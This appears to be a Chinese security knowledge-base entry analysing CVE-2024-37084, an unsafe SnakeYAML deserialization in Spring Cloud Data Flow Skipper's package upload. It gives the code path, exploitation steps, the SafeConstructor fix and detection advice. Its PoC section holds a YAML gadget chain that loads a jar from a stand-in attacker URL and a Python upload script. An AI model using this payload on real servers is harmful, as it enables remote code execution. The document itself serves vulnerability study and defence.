---
id: web-java-component-scdf-skipper-package-yaml-snakeyaml-deserialization-rce
title: Spring Cloud Data Flow Skipper 上传包内 package.yaml 由非 SafeConstructor 的 SnakeYAML 解析：任意类实例化导致 RCE
type: scenario
domain: web
path: web/java/deserialization
technique: scdf-skipper-package-yaml-unsafe-snakeyaml-constructor-rce
tags:
- web
- java
- spring
- scdf
- skipper
- snakeyaml
- deserialization
- rce
- cve-2024-37084
cve:
- CVE-2024-37084
severity: high
confidence: low
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1167
  verified_at: '2026-12-13T15:29:58+08:00'
  notes: 已对照原文与图片核对：loadPackageMetadata用非SafeConstructor的Constructor解析package.yaml并yaml.load，SafeConstructor修复一致；原文未给RCE payload且未明确影响版本，confidence=low与不填versions合理
url: /docs/web/java/deserialization/web-java-component-scdf-skipper-package-yaml-snakeyaml-deserialization-rce/
draft: false
kb_aliases:
- Spring Cloud Data Flow RCE
- Skipper package.yaml 反序列化
- CVE-2024-37084
- DefaultPackageReader loadPackageMetadata
- SnakeYAML Constructor 任意类实例化
- 包上传 YAML 反序列化
---

## 一句话结论

Skipper Server 的包上传流程在解压后由 `DefaultPackageReader.read` 遍历解压目录，命中 `package.yaml`/`package.yml` 便调用 `loadPackageMetadata`，后者用 `new Yaml(new Constructor(PackageMetadata.class, loaderOptions), representer)` 这种**非 SafeConstructor** 的 SnakeYAML 配置对攻击者上传的文件内容做 `yaml.load`；Constructor 系列会按 YAML 中的显式 `!!` 标签实例化任意类，因此只要能把恶意 package.yaml 送进解压目录（同一 upload 入口的 name 拼接可控），即可借 SnakeYAML 反序列化实现任意代码执行（原文只分析到 sink 与修复，未给出 RCE payload）。

## 原理

- **入口链路**：`/api/package/upload` → `packageService.upload` 解压 zip → `String unzippedPath = packageDir.getAbsolutePath() + "/" + name + "-" + version`，`Assert.isTrue(unpackagedFile.exists())` 通过后执行 `this.packageReader.read(unpackagedFile)`。
- **目录条件**：`unzippedPath` 是 `<解压目录>/<name>-<version>`；只要 zip 内自带同名目录（如 `lll-1.1.1/`），解压后该路径即存在，`read` 会用 `Files.walk(path, maxDepth=1)` 列出目录下文件。
- **sink 判定**：遍历时若文件名 equalsIgnoreCase `package.yaml` 或 `package.yml`，调用 `loadPackageMetadata(file)`——文件名和内容都由攻击者随 zip 控制。
- **不安全反序列化**：`loadPackageMetadata` 中 `LoaderOptions` + `new Constructor(PackageMetadata.class, loaderOptions)` 与 `yaml.load(fileContents)`。`Constructor` 不是 `SafeConstructor`：根节点虽按 `PackageMetadata` 构造，但 YAML 里任意节点只要带显式全局标签（如 `!!javax.script.ScriptEngineManager`、`!!java.net.URLClassLoader`、`!!java.net.URL`），SnakeYAML 仍会按标签 `Class.forName` 并实例化对应类、递归构造其参数——这正是 SnakeYAML 经典反序列化 RCE 的根因。
- **JDK 自带链**：常见无第三方依赖的利用是 `javax.script.ScriptEngineManager` 配合 `java.net.URLClassLoader`/`java.net.URL`，加载远程 jar 或触发后续执行；具体可用链取决于目标 JDK 版本与类路径。
- **为什么成立**：服务端把"包描述文件"当作可信结构化数据解析，却使用了可实例化任意类的 Constructor；文件写入点（上传/解压）又让攻击者完全控制该文件，两者叠加构成反序列化 RCE。
- **修复**：修复改用 `new SafeConstructor(new LoaderOptions())`（原文截图：`Yaml yaml = new Yaml(new SafeConstructor(new LoaderOptions()), new Representer(dumperOptions), dumperOptions)`），SafeConstructor 只允许标准类型，拒绝任意全局标签。

## 触发条件

- 目标为存在该问题的 Spring Cloud Data Flow / Skipper Server 版本（与任意文件写入同一 upload 入口；原文复现环境为 2.10.0 - 2.11.2 系列）。
- 能访问 `/api/package/upload` 并满足校验：`repoName` 为已存在的本地仓库（默认 `local`）、`version` 合法语义化版本、`extension=zip`。
- zip 内构造 `<name>-<version>/package.yaml`（或 package.yml），使 `unzippedPath` 存在且 `read` 能遍历到该文件。
- 目标类路径/ JDK 存在可用的 SnakeYAML 实例化链（如 ScriptEngineManager + URLClassLoader；是否需要出网取决于所选链）。

## 利用步骤

1. 本地构造 zip：包含目录 `lll-1.1.1/`，其中放恶意 `package.yaml`（内容含显式 `!!` 标签的实例化链）。
2. 将 zip 读为字节数组，向 `/api/package/upload` 提交 `repoName=local`、`name=lll`、`version=1.1.1`、`extension=zip`、`packageFileAsBytes=[...]`。
3. 服务端将 zip 解压到 `<临时目录>/lll`（含 `lll-1.1.1/`），`unzippedPath` 存在 → `packageReader.read` 遍历到 `package.yaml` → `yaml.load` 解析。
4. SnakeYAML 按恶意标签实例化类（如 URLClassLoader 加载远程 jar、ScriptEngineManager 触发），执行攻击者代码；随后可将结果外带或建立回连。
5. 若链依赖出网，确保目标可达 jar/类文件地址；若不能出网，改用目标 JDK/依赖中已有的本地 gadget。

## PoC

```text
原文未给出 RCE payload（仅分析到 yaml.load sink 与 SafeConstructor 修复），以下为 SnakeYAML 机制的示意结构，
需按 PackageMetadata 的字段与目标类路径调试，未经原文验证：

# zip 内路径：lll-1.1.1/package.yaml
name: lll
version: 1.1.1
# 任意可被 PackageMetadata 映射/嵌套的字段值携带显式全局标签：
field: !!javax.script.ScriptEngineManager
- !!java.net.URLClassLoader
  - [!!java.net.URL ["http://attacker/evil.jar"]]
```

```python
import requests
zip_bytes = open('pkg.zip', 'rb').read()   # 内含 lll-1.1.1/package.yaml
requests.post("http://skipper-server:7577/api/package/upload", json={
    "repoName": "local", "name": "lll", "version": "1.1.1",
    "extension": "zip", "packageFileAsBytes": list(zip_bytes),
})
```

## 变体与关联

- 同入口的第一条链（name 路径穿越任意文件写入）：见 [[web-java-component-scdf-skipper-upload-name-traversal-arbitrary-file-write]]；两条漏洞共用 upload 接口，本条依赖"文件可控 + 非安全 Yaml 解析"。
- 其他产品的不安全 SnakeYAML sink：[[web-java-deser-tarzancms-snakeyaml-scriptenginemanager-rce]]（同为"上传 zip 内 yaml → 非安全 Yaml.load → ScriptEngineManager RCE"，差异在产品与文件路径）、[[web-java-component-hertzbeat-yaml-import-snakeyaml-yaml-payload-rce]]、[[web-java-component-hertzbeat-snakeyaml-define-classpathxml-rce]]（同为 Constructor/类实例化面）。
- 变体：若文件名不是 package.yaml，可尝试 `manifest.yaml`/`values.yaml` 分支的解析器是否有类似问题；若 SafeConstructor 已启用，可找同版本其他 `new Yaml(...)` 用法（如配置合并路径）是否仍用默认 Constructor。
- 边界：修复版本使用 SafeConstructor、上传接口要求强认证、或目标类路径不存在可实例化链时失效。

## 检测与防御

- 代码层：SnakeYAML 一律使用 `SafeConstructor`（或 `Yaml.load` 前做白名单校验）；禁止对不可信文件 `new Yaml()`/`new Yaml(new Constructor(...))` 直接 `load`；升级到包含 CVE-2024-37084 修复的版本。
- 架构层：包描述文件使用严格 schema 校验（如 JSON Schema/白名单解析），避免"上传即可解析"的设计；解析组件运行在低权限/无出网环境。
- 检测：监控上传 zip 中出现 `package.yaml`/`package.yml` 且内容含 `!!` 全局标签（如 `!!javax.script`、`!!java.net.URLClassLoader`）；关注解析后进程发起的异常出网请求/类加载。
